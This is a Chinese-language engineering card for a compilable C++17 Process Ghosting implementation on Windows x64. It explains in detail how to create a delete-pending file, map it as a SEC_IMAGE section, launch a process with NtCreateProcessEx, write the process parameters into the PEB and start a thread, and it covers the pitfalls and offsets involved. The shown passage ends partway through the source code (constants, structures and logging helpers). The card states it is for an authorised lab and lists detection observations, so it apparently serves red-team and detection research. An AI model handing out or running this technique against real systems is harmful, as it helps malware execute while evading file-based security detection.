# Process Ghosting（R-C2X-21）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64，NTFS 卷） ｜ 依赖与版本：Windows SDK 10.0.22621、MSVC 19.3x、`kernel32.lib`、`ntdll.dll`（运行时 `GetProcAddress` 解析） ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机；`<PAYLOAD_PE>` 为操作者自备无害 PE32+/AMD64 测试文件，不接触任何既存进程或第三方目标；对自建临时文件具备 `DELETE` 权限，无需 SeDebugPrivilege ｜ 动作：CreateFile(临时文件, DELETE) → 写 payload PE → NtSetInformationFile(FileDispositionInformation) 置删除挂起 → NtCreateSection(SEC_IMAGE) → 关闭文件句柄 → NtCreateProcessEx(Section) → 构造进程参数后 NtCreateThreadEx ｜ 占位符：`<PAYLOAD_PE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-21 的完整可编译 C++17 单文件实现，源文件保存为 `ProcessGhosting.cpp`（UTF-8 无 BOM）。程序在隔离靶场内自己创建一个临时文件，写入自备无害 PE，置删除挂起后由该文件建 `SEC_IMAGE` 节，随即关闭文件句柄完成删除，再以该节调用 `NtCreateProcessEx` 造进程、写入进程参数并用 `NtCreateThreadEx` 起主线程。磁盘上不保留与运行映像对应的可执行文件。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：4 个占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，`stderr` 输出 JSON Lines，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡只使用 D02 已登记的占位符：`<PAYLOAD_PE>`（path，默认 `./payload/demo.exe`，≤64 MiB）、`<LOG_LEVEL>`（enum，默认 `INFO`）、`<CONFIG_FILE>`（入口，默认 `./cskf.json`）。编译期默认值只是占位符：正式运行必须由命令行、环境变量或 JSON 显式提供 `<PAYLOAD_PE>`，且路径不得落在系统目录或 Program Files 下；只有宏默认值可用或命中系统目录护栏时退出 1（`E_ARG`）。

安全边界与输入条件：

- `<PAYLOAD_PE>` 与临时文件都是操作者自备的无害测试内容（例如自行编译的、只写本地日志后退出的最小控制台 PE）。本卡不提供载荷 PE、不提交二进制或样例 PE，不连接 C2、不下载文件、不绕过或关闭 EDR。禁止对系统进程、PPL/受保护进程、第三方软件、生产主机或他人文件操作。
- 位数一致：本程序、`<PAYLOAD_PE>` 与目标系统均为 AMD64 / PE32+（`IMAGE_FILE_MACHINE_AMD64 = 0x8664`，可选头 `Magic = 0x20B`）。32 位变体在 64 位系统上的兼容性未核对；上游 `process_ghosting/README.md` 明确提示其 32 位版本仅支持 32 位系统，本卡不覆盖该组合。
- 无加载器初始化：`NtCreateProcessEx` 不走 `CreateProcessW` / `NtCreateUserProcess`，内核只建立进程对象与映像节映射，不调用 `LdrpInitializeProcess`，不会解析导入表、不执行 TLS 回调、不初始化 CRT 之外的加载器结构。因此 `<PAYLOAD_PE>` 必须是无外部导入（导入目录、延迟导入目录、CLR 头、TLS 目录均为空）的最小自包含测试 PE；不满足时退出 3（`E_VERIFY`）。
- 文件系统前提：删除挂起是 NTFS 语义；网络共享、FAT/exFAT、ReFS 或其它过滤驱动介入的卷未实测，写卡时回填。
- 异常清理：临时文件在 `NtCreateSection(SEC_IMAGE)` 成功并 `NtClose` 后自动删除；此前失败则取消删除挂起并删除临时文件；`NtCreateProcessEx` 之后、初始线程创建之前失败则终止本卡创建的子进程，不留悬挂进程。

### 调用链关键约定与易错点

1. **`FILE_FLAG_DELETE_ON_CLOSE` 与 `NtSetInformationFile` 的差异**：Win32 `CreateFileW` 的 `FILE_FLAG_DELETE_ON_CLOSE`（对应 `NtCreateFile` 的 `FILE_DELETE_ON_CLOSE` 选项）在打开/创建时就置位删除标记，无法在同一句柄上取消；此后按路径再次打开会失败（`STATUS_DELETE_PENDING`），且对已经映射为 `SEC_IMAGE` 的文件再尝试该标志会返回 `ERROR_SHARING_VIOLATION`。本卡按清单链路先以 `NtCreateFile(..., DELETE | GENERIC_READ | GENERIC_WRITE, FILE_SUPERSEDE, ...)` 创建临时文件并写入 PE，再调用 `NtSetInformationFile(FileDispositionInformation = 13)` 传 `FILE_DISPOSITION_INFORMATION { DeleteFile = TRUE }`；置位时机可控，且在置位前可用 `DeleteFile = FALSE` 取消。WDK 文档提示置位后该句柄只应执行 `NtClose`，故本卡不在置位后写文件（上游 `process_ghosting` 先置位再 `NtWriteFile`，与本卡顺序相反，二者在自有临时文件上都能形成删除挂起，但本卡顺序与 WDK 约束一致）。
2. **`FileDispositionInformationEx` 的用途与标志**：`FileDispositionInformationEx = 64` 接受 `FILE_DISPOSITION_INFORMATION_EX { ULONG Flags }`，常用值 `FILE_DISPOSITION_DO_NOT_DELETE (0x0)`、`FILE_DISPOSITION_DELETE (0x1)`、`FILE_DISPOSITION_POSIX_SEMANTICS (0x2)`、`FILE_DISPOSITION_FORCE_IMAGE_SECTION_CHECK (0x4)`、`FILE_DISPOSITION_ON_CLOSE (0x8)`、`FILE_DISPOSITION_IGNORE_READONLY_ATTRIBUTE (0x10)`。本卡 `--disposition ex` 分支只置 `FILE_DISPOSITION_DELETE`，与经典分支语义等价；不使用 `FILE_DISPOSITION_POSIX_SEMANTICS`（它会改变名字从命名空间消失与数据流可访问的时机）和 `FILE_DISPOSITION_ON_CLOSE`（它把删除推迟到关闭时置位，改变删除挂起窗口）。`FileDispositionInformationEx` 与上述扩展标志的可用起始版本及各 Windows 10/11 build 的行为差异未在靶场核对，写卡时回填。两类调用都要求句柄具备 `DELETE` 权限；映射完成后再置位通常得到 `STATUS_CANNOT_DELETE (0xC0000121)`。
3. **删除挂起、SEC_IMAGE 与关闭句柄的时序**：必须在文件句柄仍打开、且 `SEC_IMAGE` 节尚未建立前完成写入和置删除挂起；随后 `NtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile)`。内存管理器在创建映像节时按 PE 头映射并缓存映像页，此后 `NtClose(hFile)` 最后一个文件句柄关闭，NTFS 完成取消链接，按路径再打开返回 `STATUS_FILE_DELETED (0xC0000123)`；但 `hSection` 仍持有映像，可供 `NtCreateProcessEx` 使用。顺序颠倒（先关文件再建节、或先建节再置删除挂起）分别得到 `STATUS_FILE_DELETED` 与 `STATUS_CANNOT_DELETE`。`SEC_IMAGE` 忽略 `MaximumSize`，页保护由节的映像属性与 PE 节属性决定，不产生私有 RWX 页。
4. **`NtCreateProcessEx` 与 `RTL_USER_PROCESS_PARAMETERS` 构造**：签名为 `NtCreateProcessEx(&hProcess, DesiredAccess, ObjectAttributes, ParentProcess, Flags, SectionHandle, DebugPort, ExceptionPort, InJob)`；`SectionHandle` 传上一步的 `hSection`，`ParentProcess` 传 `NtCurrentProcess()`，`Flags` 用 `PS_INHERIT_HANDLES (0x4)`，`InJob = FALSE`。它不建立正常的命令行、环境与进程参数，需要自己用 `RtlCreateProcessParametersEx(..., RTL_USER_PROC_PARAMS_NORMALIZED)` 生成本地参数块，再把整块 `Length` 字节复制到目标进程**与本地完全相同的虚拟地址**（`VirtualAllocEx` 指定该地址，不允许重定位），以保持归一化块内的 `UNICODE_STRING.Buffer` 与 `Environment` 相对偏移有效；环境块若被引用为独立地址，同样按原地址复制。最后 `NtWriteVirtualMemory` 把远程参数块地址写入子进程 `PEB+0x20`（x64 `ProcessParameters` 偏移），并按需复制环境块。复制失败不能退化为“换地址重写”，那样会使内部偏移全部失效。
5. **`NtCreateThreadEx` 入口定位**：用 `NtQueryInformationProcess(ProcessBasicInformation = 0)` 取子进程 `PebBaseAddress`（`MY_PROCESS_BASIC_INFORMATION` 为 0x30 字节），`NtReadVirtualMemory` 读子进程 PEB，取 `PEB+0x10`（x64 `ImageBaseAddress`），入口 `EA = ImageBaseAddress + OptionalHeader.AddressOfEntryPoint (PE32+ 可选头 +0x10)`。不能直接用 `<PAYLOAD_PE>` 的 `OptionalHeader.ImageBase`：映像节的实际加载基址应以后续 PEB 为准。随后 `NtCreateThreadEx(&hThread, ..., hProcess, (PVOID)EA, nullptr, 0, 0, 0, 0, nullptr)` 创建唯一初始线程，`Argument` 传空；CRT 启动代码从 `PEB.ProcessParameters` 取命令行与环境。若未写参数或写入位置错误，线程会在 CRT 初始化阶段访问空指针并异常退出。
6. **Windows 10/11 行为差异与限制**：`PsSetCreateProcessNotifyRoutineEx` 实际在首个线程创建时触发，此时文件已删除，回调中的 `PS_CREATE_NOTIFY_INFO.FileObject` 指向已删文件且 `FileOpenNameAvailable` 常为假；不同 build 对 `ImageFileName`、`CommandLine` 与 `FileObject` 的填充可能有差异，写卡时回填。`SEC_IMAGE` 映射通常按 PE 首选基址进行，本卡不处理重定位（无加载器且未做 `.reloc` 修正），仅当 PEB 基址与首选基址相同时天然可用；基址不等时的重定位需求写卡时回填。启用 VBS/HVCI、ASR 规则或 EDR 内核回调的环境可能拦截 `NtSetInformationFile` + `NtCreateSection(SEC_IMAGE)` + `NtCreateProcessEx` 序列，未实测，写卡时回填。
7. **失败分支要点**：`NtCreateFile` 失败常见于路径不可写或文件被占（4 `E_PERM` 或 2）；`NtWriteFile` 短写归 3（`E_VERIFY`）；置删除挂起返回 `STATUS_CANNOT_DELETE (0xC0000121)` 归 3；`NtCreateSection` 返回 `STATUS_INVALID_IMAGE_FORMAT (0xC000007B)` 归 3；`NtCreateProcessEx` 返回 `STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0xC0000454)` 归 3；参数块无法在原地分配归 2（`E_INTERNAL`）；子进程退出码非 0 归 2；等待超时则 `TerminateProcess` 本卡创建的测试子进程并归 2（`E_TIMEOUT`）。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<PAYLOAD_PE>` | path，默认 `./payload/demo.exe`；≤64 MiB；不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload` | 写入临时文件并由 `SEC_IMAGE` 映射的自备无害测试 PE，须为 AMD64 PE32+ 且无外部导入 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有的程序选项（不是 D02 占位符）：`--wait-ms 1000..600000`（默认 `5000`）、`--disposition classic|ex`（默认 `classic`，选择 `FileDispositionInformation` 或 `FileDispositionInformationEx`）、`--selftest`（只校验配置合并、路径护栏与 PE 头，不创建临时文件或进程）、`--help`（打印用法退出 0）。合并优先级为 `命令行 > CSKF_* > JSON > 编译期宏`；`<PAYLOAD_PE>` 必须至少来自命令行、环境变量或 JSON，只有编译期默认值可用时退出 1（`E_ARG`）。`--wait-ms` 非整数或越界归 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象归 3（`E_JSON`）；字段类型不符归 3（`E_VERIFY`）；显式指定的配置文件不存在归 1（`E_ARG`）。环境变量复制进子进程前会过滤 `CSKF_*` 前缀，避免靶场注入值进入子进程环境。

隔离靶场用的 `cskf.json` 示例（仅本卡字段）：

```json
{
  "payload_pe": "./payload/demo.exe",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`payload_pe` 换成操作者自备无害测试 PE，须为 AMD64 PE32+、无外部导入，且路径不得位于系统目录或 Program Files；该文件不含真实地址、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.loaded` 只记规范化路径与日志级别，未知字段只记一次计数告警，不打印字段名与字段值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `ghost`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`api.resolved`、`pe.checked`、`file.created`、`file.written`、`file.disposition`、`section.created`、`file.deleted`、`process.created`、`peb.read`、`params.ready`、`thread.created`、`process.exited`、`terminate.ok`。

一条虚构的成功流程日志示例（时间戳、路径与字节数均为示意值，不是实测输出；实际日志中反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"ghost","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: payload=C:\\CSKF\\lab\\demo.exe wait_ms=5000 disposition=classic log_level=INFO"}
{"ts":"2026-12-22T08:00:00.131Z","level":"INFO","component":"ghost","event":"file.disposition","session_id":"","task_id":"","rc":0,"msg":"delete pending set via FileDispositionInformation"}
{"ts":"2026-12-22T08:00:00.134Z","level":"INFO","component":"ghost","event":"file.deleted","session_id":"","task_id":"","rc":0,"msg":"file handle closed; deletion completed"}
{"ts":"2026-12-22T08:00:00.136Z","level":"INFO","component":"ghost","event":"process.created","session_id":"","task_id":"","rc":0,"msg":"process created from section: pid=1234"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"ghost","event":"process.exited","session_id":"","task_id":"","rc":0,"msg":"ghost process exited: exit_code=0"}
```
条件：日志中的路径、基址与 PID 只用于说明字段含义，不记入正式卡文档或提交记录；`stderr` 重定向到文件时只保留在当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志只含路径、PE 元信息、NTSTATUS、Win32 错误码、读写字节数与退出码，不写 PE 内容、哈希原文或任何凭据；按 D02 第 4.3 节脱敏。

条件：仅在已授权隔离靶场或自有测试虚拟机使用；`<PAYLOAD_PE>` 为自备无害 AMD64 PE32+ 最小测试文件，无外部导入、TLS 与 CLR 目录，路径不在系统目录或 Program Files；临时文件在系统临时目录创建并在关闭句柄时删除；禁止对系统进程、PPL/受保护进程、第三方软件或生产主机运行，禁止提交编译产物、PE 样本与真实恶意载荷；`--selftest` 只做离线配置与 PE 校验。
检测/噪声：一次成功运行产生临时文件创建/删除（Sysmon 11/23/26）、由 `NtCreateProcessEx(Section)` 创建且磁盘无对应文件的进程、对子进程 `PEB` 与参数块的写入，以及 `NtCreateThreadEx` 初始线程；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessGhosting.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessGhosting.exe`，编译产物不提交）。

## 代码单元

源码按职责分为 10 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `ProcessGhosting.cpp`。

### 1. 文件头、编译期默认值与 NT/PEB 布局常量

本段给出 `ProcessGhosting.cpp` 的编译前提、标准库头文件、三个 D02 编译期占位符默认宏，以及不引入 `winternl.h` 时手写的内核信息类常量、NTSTATUS 码与 x64 `OBJECT_ATTRIBUTES`/`IO_STATUS_BLOCK`/`FILE_DISPOSITION_INFORMATION`/`PROCESS_BASIC_INFORMATION`/`PEB`/`RTL_USER_PROCESS_PARAMETERS` 最小布局。它只提供编译期声明与初始化辅助 `myInitObjAttr`，不发起系统调用；默认宏仅在命令行、环境变量与 JSON 均未提供时兜底，正式运行会因 `<PAYLOAD_PE>` 未显式提供而由 `wmain` 退出 1（`E_ARG`）。

```cpp
// ProcessGhosting.cpp 第 1/10 段：文件头、编译期默认值与 NT/PEB 布局常量
// Process Ghosting（R-C2X-21）：仅隔离靶场、仅自备无害 AMD64 PE32+ 测试文件。
// 依赖 Windows SDK 10.0.22621 / MSVC 19.3x / kernel32.lib；ntdll 导出运行时解析。
// 构建：cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessGhosting.cpp kernel32.lib
// 头文件分两组：windows.h/winnt.h 提供 Win32 API 与 IMAGE_* 常量；以下标准库分别提供
// min、字符分类、UTC 时间、定宽整数、格式化/文件读写、wcstoul、宽字符与路径比较、字符串与容器。
#include <windows.h>  // Win32 与 PE 结构定义
#include <winnt.h>  // PE 头常量（IMAGE_FILE_MACHINE_AMD64 等）
#include <algorithm>  // std::min 等算法
#include <cctype>  // _wcsnicmp 等宽字符比较
#include <chrono>  // std::chrono 时钟（本文件未直接使用，保留依赖）
#include <cstdint>  // uint8_t / uint16_t / uint32_t / uint64_t / uintptr_t
#include <cstdio>  // std::snprintf / std::printf / stderr
#include <cstdlib>  // std::getenv / wcstoul 等 CRT 函数
#include <cstring>  // std::memcmp / std::strlen
#include <cwchar>  // wcslen 等宽字符长度
#include <fstream>  // std::ifstream 读取配置与 PE
#include <iterator>  // std::istreambuf_iterator 一次读入文件
#include <map>  // std::map 保存 JSON 对象成员
#include <string>  // std::string / std::wstring
#include <vector>  // std::vector 保存字节、环境与参数

// 三个默认宏对应 D02 占位符 <PAYLOAD_PE>、<LOG_LEVEL>、<CONFIG_FILE>；
// 可在编译命令行用 /DCSKF_*_DEFAULT=... 覆盖；未显式提供时正式运行须由 CLI/env/JSON 指定。
// 编译期默认值只是 D02 占位符；正式运行须由命令行 / CSKF_* 环境变量 / JSON 显式提供。
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"  // <PAYLOAD_PE> 的默认占位符，不含真实路径
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"  // <LOG_LEVEL> 默认 INFO
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"  // <CONFIG_FILE> 默认 ./cskf.json
#endif

// 不引入 winternl.h，避免其结构体与 Windows SDK 定义冲突；以下常量与结构体按 x64 ABI 手写最小布局。
// 信息类与标志位：13/64 为删除挂起信息类，DELETE 只置删除位，NORMALIZED 表示参数块内偏移已归一化，
// PS_INHERIT_HANDLES 让子进程继承句柄，SEC_IMAGE 要求按 PE 映像语义建立节（忽略 MaximumSize）。
// ---- 未公开/内核态头文件常量与最小结构体定义（不引入 winternl.h，避免与 SDK 类型冲突） ----
constexpr int FileDispositionInformation = 13;  // FileDispositionInformation = 13：经典删除挂起信息类
constexpr int FileDispositionInformationEx = 64;  // FileDispositionInformationEx = 64：扩展删除挂起信息类
constexpr ULONG FILE_DISPOSITION_DELETE = 0x00000001; // 仅置删除挂起，不用 POSIX/ON_CLOSE 变体  // 仅置 FILE_DISPOSITION_DELETE，不用 POSIX/ON_CLOSE 变体
constexpr ULONG RTL_USER_PROC_PARAMS_NORMALIZED = 0x00000001;  // 归一化参数块标志：内部指针/偏移相对块基址
constexpr ULONG PS_INHERIT_HANDLES = 0x00000004;  // NtCreateProcessEx 继承父进程句柄标志
constexpr ULONG SEC_IMAGE = 0x00100000;  // 按 PE 映像格式建立节的标志（忽略 MaximumSize）
// NTSTATUS 常量取自 WDK/NTSTATUS 公开值，用于 classifyNt 分类与日志对照；最高位为 1 表示失败。
constexpr NTSTATUS STATUS_SUCCESS = (NTSTATUS)0x00000000;  // STATUS_SUCCESS：唯一成功状态
constexpr NTSTATUS STATUS_INFO_LENGTH_MISMATCH = (NTSTATUS)0xC0000004;  // PBI 缓冲区长度不足时返回
constexpr NTSTATUS STATUS_INVALID_PARAMETER = (NTSTATUS)0xC000000D;  // 参数或信息类非法时返回
constexpr NTSTATUS STATUS_ACCESS_DENIED = (NTSTATUS)0xC0000022;  // 拒绝访问，归 E_PERM(4)
constexpr NTSTATUS STATUS_SHARING_VIOLATION = (NTSTATUS)0xC0000043;  // 文件被占用或共享冲突，归 E_PERM(4)
constexpr NTSTATUS STATUS_DELETE_PENDING = (NTSTATUS)0xC0000056;  // 删除挂起期间按路径再打开返回，归 E_VERIFY(3)
constexpr NTSTATUS STATUS_INVALID_IMAGE_FORMAT = (NTSTATUS)0xC000007B;  // 非有效 PE 映像，归 E_VERIFY(3)
constexpr NTSTATUS STATUS_CANNOT_DELETE = (NTSTATUS)0xC0000121;  // 映射后尝试置删除挂起或句柄权限不足时返回，归 E_VERIFY(3)
constexpr NTSTATUS STATUS_FILE_DELETED = (NTSTATUS)0xC0000123;  // 最后一个句柄关闭后按原路径打开返回，归 E_VERIFY(3)
constexpr NTSTATUS STATUS_IMAGE_MACHINE_TYPE_MISMATCH = (NTSTATUS)0xC0000454;  // 32/64 位映像不匹配，归 E_VERIFY(3)

// OBJECT_ATTRIBUTES 的等价手写形式，供 NtCreateFile 传入 NT 路径 \\??\\<Win32 路径>。
// OBJECT_ATTRIBUTES：InitializeObjectAttributes 的等价手写形式，Local 参数名在内核文档中的对应项。
struct MY_OBJECT_ATTRIBUTES {  // 结构体字节长度
    ULONG Length;  // 根目录句柄，未使用
    HANDLE RootDirectory;  // 指向 NT 路径字符串
    PUNICODE_STRING ObjectName;  // OBJ_CASE_INSENSITIVE 等属性
    ULONG Attributes;  // 安全描述符，未使用
    PVOID SecurityDescriptor;  // 安全服务质量，未使用
    PVOID SecurityQualityOfService;
};
// myInitObjAttr：按 NtCreateFile 要求初始化对象属性。输入结构体引用与对象名指针，无返回值；
// 采用 OBJ_CASE_INSENSITIVE（NT 路径大小写不敏感），根句柄与安全描述符留空；无失败分支。
inline void myInitObjAttr(MY_OBJECT_ATTRIBUTES& oa, PUNICODE_STRING name) {
    oa.Length = sizeof(oa); oa.RootDirectory = nullptr; oa.ObjectName = name;  // 长度与根句柄；对象名指向调用方 NT 路径
    oa.Attributes = OBJ_CASE_INSENSITIVE; oa.SecurityDescriptor = nullptr;  // 大小写不敏感匹配，安全字段留空
    oa.SecurityQualityOfService = nullptr;  // 安全描述符与服务质量均不设置
}
// IO_STATUS_BLOCK：NtCreateFile/NtWriteFile/NtSetInformationFile 共用；Information 对写操作为实际写入字节数。
struct MY_IO_STATUS_BLOCK {
    union { NTSTATUS Status; ULONG_PTR Pointer; };  // Status 与 Pointer 共用同一 8 字节存储
    ULONG_PTR Information; // 对 NtWriteFile 为实际写入字节数  // 对 NtWriteFile 为实际写入字节数
};
// 删除挂起信息结构：经典形式必须是 4 字节（BOOLEAN + 3 字节填充），内核按此布局解析；
// 扩展形式只置 FILE_DISPOSITION_DELETE，不使用 POSIX_SEMANTICS/ON_CLOSE 变体以免改变删除时机。
// sizeof 必须为 4：内核按 FILE_DISPOSITION_INFORMATION（BOOLEAN + 3 字节填充）解析
struct MY_FILE_DISPOSITION_INFORMATION { BOOLEAN DeleteFile; BYTE Reserved[3]; };  // 4 字节布局：BOOLEAN + 3 字节填充，DeleteFile=TRUE 置挂起、FALSE 撤销
struct MY_FILE_DISPOSITION_INFORMATION_EX { ULONG Flags; };  // 扩展信息类只含 ULONG Flags
struct MY_LARGE_INTEGER { LONGLONG QuadPart; }; // 与 LARGE_INTEGER 布局一致，供偏移量参数使用  // 与 LARGE_INTEGER 布局一致，供 ByteOffset 使用

// x64 PROCESS_BASIC_INFORMATION（0x30 字节）：PebBaseAddress 在 +0x08，用于定位本地与子进程 PEB。
// x64 PROCESS_BASIC_INFORMATION（0x30 字节）：PebBaseAddress 在 +0x08。
struct MY_PROCESS_BASIC_INFORMATION {
    NTSTATUS ExitStatus;             // +0x00  // +0x00 退出状态
    PVOID PebBaseAddress;            // +0x08  // +0x08 进程 PEB 地址
    ULONG_PTR AffinityMask;          // +0x10  // +0x10 亲和性掩码
    LONG BasePriority;               // +0x18  // +0x18 基础优先级
    ULONG_PTR UniqueProcessId;       // +0x20  // +0x20 唯一进程 ID
    ULONG_PTR InheritedFromUniqueProcessId; // +0x28  // +0x28 父进程 ID
};
// x64 PEB 前 0x28 字节：ImageBaseAddress 在 +0x10（入口基址），ProcessParameters 在 +0x20。
// x64 PEB 前 0x28 字节：ImageBaseAddress +0x10，ProcessParameters +0x20。
struct MY_PEB {  // 4 个 BOOLEAN 共占 +0x00..+0x03
    BOOLEAN InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, Spare;  // +0x04 起 4 字节对齐填充
    PVOID Mutant;            // +0x08  // +0x08 进程互斥体
    PVOID ImageBaseAddress;  // +0x10  // +0x10 映像加载基址，用于计算入口
    PVOID Ldr;               // +0x18  // +0x18 加载器数据表
    PVOID ProcessParameters; // +0x20  // +0x20 进程参数块指针
};
// x64 RTL_USER_PROCESS_PARAMETERS 前 0x88 字节：Length 在 +0x04，Environment 在 +0x80；
// 归一化块内 UNICODE_STRING.Buffer 与环境指针可能是相对块基址的偏移，故必须按原地址复制。
// x64 RTL_USER_PROCESS_PARAMETERS 前 0x88 字节：Length +0x04，Environment +0x80。
struct MY_RTL_DRIVE_LETTER_CURDIR {
    USHORT Flags, Length; ULONG Time; UNICODE_STRING DosPath; // 共 0x18 字节  // 共 0x18 字节，含 DosPath
};
struct MY_RTL_USER_PROCESS_PARAMETERS {
    ULONG MaximumLength, Length, Flags, DebugFlags; // +0x00..+0x0F  // +0x00..+0x0F 长度与标志位
    HANDLE ConsoleHandle;                           // +0x10  // +0x10 控制台句柄
    ULONG ConsoleFlags;                             // +0x18（后跟 4 字节对齐填充）  // +0x18 控制台标志（后跟 4 字节对齐填充）
    HANDLE StandardInput, StandardOutput, StandardError; // +0x20..+0x38  // +0x20..+0x38 标准输入/输出/错误句柄
    MY_RTL_DRIVE_LETTER_CURDIR CurrentDirectory;    // +0x38  // +0x38 当前目录（0x18 字节）
    UNICODE_STRING DllPath, ImagePathName, CommandLine; // +0x50..+0x80  // +0x50..+0x80 DLL 路径、映像路径与命令行
    PVOID Environment;                              // +0x80  // +0x80 环境块指针，可能是相对偏移或绝对地址
};
```
条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可在 `cl` 命令行用 `/DCSKF_*_DEFAULT=...` 覆盖三个默认宏，默认值只作隔离靶场占位符。
检测/噪声：无独立行为，随主流程（主流程 runGhost）触发；本段只有编译期声明、宏与内联的 `myInitObjAttr`，运行时不产生文件、进程或网络事件。

### 2. JSON Lines 日志与编码工具

本段实现 `stderr` 上的 JSON Lines 输出与字符编码工具：按 `g_minLevel` 过滤日志，把宽字符路径与消息转成 UTF-8、按 RFC 8259 转义并截断至 256 字符，再按 D02 第 4 节字段顺序输出单行对象，统一处理 UTC 毫秒时间戳、可选 `err`/`bytes`/`duration_ms`，并由 `LOG` 宏映射级别常量。输入为事件名、级别、结果码与消息，输出为单行 JSON；编码失败返回空串，日志写失败不改变程序退出码。

```cpp
// ProcessGhosting.cpp 第 2/10 段：JSON Lines 日志与编码工具
// ---- 日志与编码工具：stderr JSON Lines，字段按 D02 第 4 节 ----
// g_minLevel：全局日志过滤阈值，0=DEBUG、1=INFO、2=WARN、3=ERROR；由合并后的 <LOG_LEVEL> 覆盖。
int g_minLevel = 1; // DEBUG=0, INFO=1, WARN=2, ERROR=3  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
// wideToUtf8：把 Win32 宽字符路径/消息转为 UTF-8 供 JSON 输出。输入 wstring，返回 UTF-8 字符串；
// 先以空目标缓冲查询所需字节数再转换，空串或转换失败返回空串；调用方不单独检查转换失败。
std::string wideToUtf8(const std::wstring& w) {
    if (w.empty()) return "";  // 空宽串直接返回空结果
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);  // 第一次调用仅查询转换所需字节数
    std::string out((size_t)(n > 0 ? n : 0), '\0');  // 按查询长度分配输出；查询失败时分配 0 字节
    if (n > 0) WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &out[0], n, nullptr, nullptr);  // 实际转换；返回串由调用方按 UTF-8 使用
    return out;  // 转换结果（失败或空输入时为空串）
}
// utf8ToWide：严格校验 UTF-8 并转为 UTF-16 供宽字符 API 使用。输入 UTF-8 字节串，返回 wstring；
// MB_ERR_INVALID_CHARS 使非法 UTF-8（含截断与代理编码）返回空串，空输入或长度查询失败同样返回空串。
std::wstring utf8ToWide(const std::string& s) {
    if (s.empty()) return L"";  // 空串直接返回空宽串
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), nullptr, 0);  // MB_ERR_INVALID_CHARS 使非法 UTF-8 序列返回 -1
    if (n <= 0) return L"";  // 长度查询失败或非法 UTF-8 时返回空宽串
    std::wstring out((size_t)n, L'\0');  // 按查询长度分配 UTF-16 缓冲
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), &out[0], n);  // 实际转换并忽略返回码（长度已由查询确定）
    return out;  // 转换结果（失败时为空串）
}
// jsonEscape：把 msg/err 转义为 JSON 字符串内容（不含外层引号）。输入任意字节串，返回转义后文本；
// 按 RFC 8259 转义引号、反斜杠与 <0x20 控制字符，合法 UTF-8 多字节原样保留，超过 256 字符截断。
std::string jsonEscape(const std::string& s) {
    static const char* hex = "0123456789abcdef";  // 十六进制数字表，供 \u00xx 转义使用
